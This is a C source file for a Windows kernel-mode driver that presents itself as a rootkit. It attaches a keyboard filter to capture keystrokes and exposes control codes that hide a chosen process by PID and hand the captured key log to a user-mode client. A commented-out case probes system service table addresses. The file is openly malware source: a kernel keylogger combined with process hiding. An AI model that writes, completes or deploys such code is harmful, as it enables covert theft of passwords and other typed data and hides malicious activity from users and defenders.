#include "driver.h"
#include "MemoryHelper.h"


PDEVICE_OBJECT g_DeviceObject = NULL; 
UNICODE_STRING g_SymbolicLink = RTL_CONSTANT_STRING(SYMLINK_NAME);
ZWQUERYSYSTEMINFORMATION g_pZwQuerySystemInformation = NULL;
volatile BOOLEAN g_Unloading = FALSE;


VOID UnloadDriver(_In_ PDRIVER_OBJECT DriverObject)
{
    DbgPrint("[*] Starting driver unload...\n");

    
    g_Unloading = TRUE;

    
    LARGE_INTEGER interval;
    interval.QuadPart = -10 * 1000 * 1000; 
    KeDelayExecutionThread(KernelMode, FALSE, &interval);

   
    DriverObject->MajorFunction[IRP_MJ_READ] = NULL;

    
    if (g_KbdLowerDevice) {
        IoDetachDevice(g_KbdLowerDevice);
        g_KbdLowerDevice = NULL;
    }

    
    if (g_KbdFilterDevice) {
        IoDeleteDevice(g_KbdFilterDevice);
        g_KbdFilterDevice = NULL;
    }

    
    IoDeleteSymbolicLink(&g_SymbolicLink);

   
    if (g_DeviceObject) {
        IoDeleteDevice(g_DeviceObject);
        g_DeviceObject = NULL;
    }

    DbgPrint("[+] Driver unloaded cleanly\n");
}



VOID InitializeZwQuerySystemInformation()
{

    UNICODE_STRING routineName;
    RtlInitUnicodeString(&routineName, L"ZwQuerySystemInformation");
    g_pZwQuerySystemInformation = (ZWQUERYSYSTEMINFORMATION)MmGetSystemRoutineAddress(&routineName);

    if (!g_pZwQuerySystemInformation)
    {
        DbgPrint("[-] Failed to find ZwQuerySystemInformation\n");
    }
    else
    {
        DbgPrint("[+] ZwQuerySystemInformation found!\n");
    }
}


NTSTATUS RootkitDispatchCreateClose(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

NTSTATUS DispatchKbdRead(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);

    if (g_Unloading || g_KbdLowerDevice == NULL) {
        Irp->IoStatus.Status = STATUS_DEVICE_NOT_READY;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_DEVICE_NOT_READY;
    }

    IoSkipCurrentIrpStackLocation(Irp);
    IoSetCompletionRoutine(Irp, KbdReadCompletion, NULL, TRUE, TRUE, TRUE);
    return IoCallDriver(g_KbdLowerDevice, Irp);
}

NTSTATUS RootkitDispatchDeviceControl(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION ioStack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_SUCCESS;
   // ULONG64 SsdtBase, funaddress;
    ULONG OutputBufferLength = ioStack->Parameters.DeviceIoControl.OutputBufferLength;
    ULONG IputBufferLength = ioStack->Parameters.DeviceIoControl.InputBufferLength;
    ULONG ioControlCode = ioStack->Parameters.DeviceIoControl.IoControlCode;
    PVOID buffer = Irp->AssociatedIrp.SystemBuffer;

    Irp->IoStatus.Information = 0; // Default, updated only if needed

    switch (ioControlCode)
    {
    case IOCTL_HIDE_PROCESS:
        if (IputBufferLength >= sizeof(ULONG)) {
            ULONG pid = *(ULONG*)buffer;
            BOOL isStrict = TRUE;
            status = DKHidingProcess(pid, isStrict);
        }
        else {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;

    /*case IOCTL_TEST:
        if (OutputBufferLength >= sizeof(SsdtBase)) {
           
           GetSsdtBase(&SsdtBase);
           GetSSDTFunctionAddress(2, SsdtBase, &funaddress);
            RtlCopyMemory(buffer, &funaddress, sizeof(funaddress));
            Irp->IoStatus.Information = sizeof(funaddress);
            status = STATUS_SUCCESS;
        }
        else {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;*/
    case IOCTL_KEYLOGGER:
    {
        
        ULONG len = min(g_KeyLogIndex, OutputBufferLength);
        RtlCopyMemory(buffer, g_KeyLogBuffer, len);
        Irp->IoStatus.Information = len;
        g_KeyLogIndex = 0;
        status = STATUS_SUCCESS;
    }
    break;

    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}


NTSTATUS DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    NTSTATUS status;
    UNICODE_STRING devName = RTL_CONSTANT_STRING(DEVICE_NAME);
    

    status = IoCreateDevice(
        DriverObject,
        0,
        &devName,
        FILE_DEVICE_UNKNOWN,
        0,
        FALSE,
        &g_DeviceObject
    );

    if (!NT_SUCCESS(status)) {
        DbgPrint("[-] Failed to create device\n");
        return status;
    }

    status = IoCreateSymbolicLink(&g_SymbolicLink, &devName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_DeviceObject);
        DbgPrint("[-] Failed to create symbolic link\n");
        return status;
    }

    status = AttachKeyboardFilter(DriverObject);
    if (!NT_SUCCESS(status)) {
        DbgPrint("Failed to attach keyboard filter: 0x%X\n", status);
    }

    for (int i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; ++i)
        DriverObject->MajorFunction[i] = RootkitDispatchCreateClose;


    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = RootkitDispatchDeviceControl;
    DriverObject->DriverUnload = UnloadDriver;
    DriverObject->MajorFunction[IRP_MJ_READ] = DispatchKbdRead;


    

    DbgPrint("[+] Driver loaded\n");
    return STATUS_SUCCESS;
}
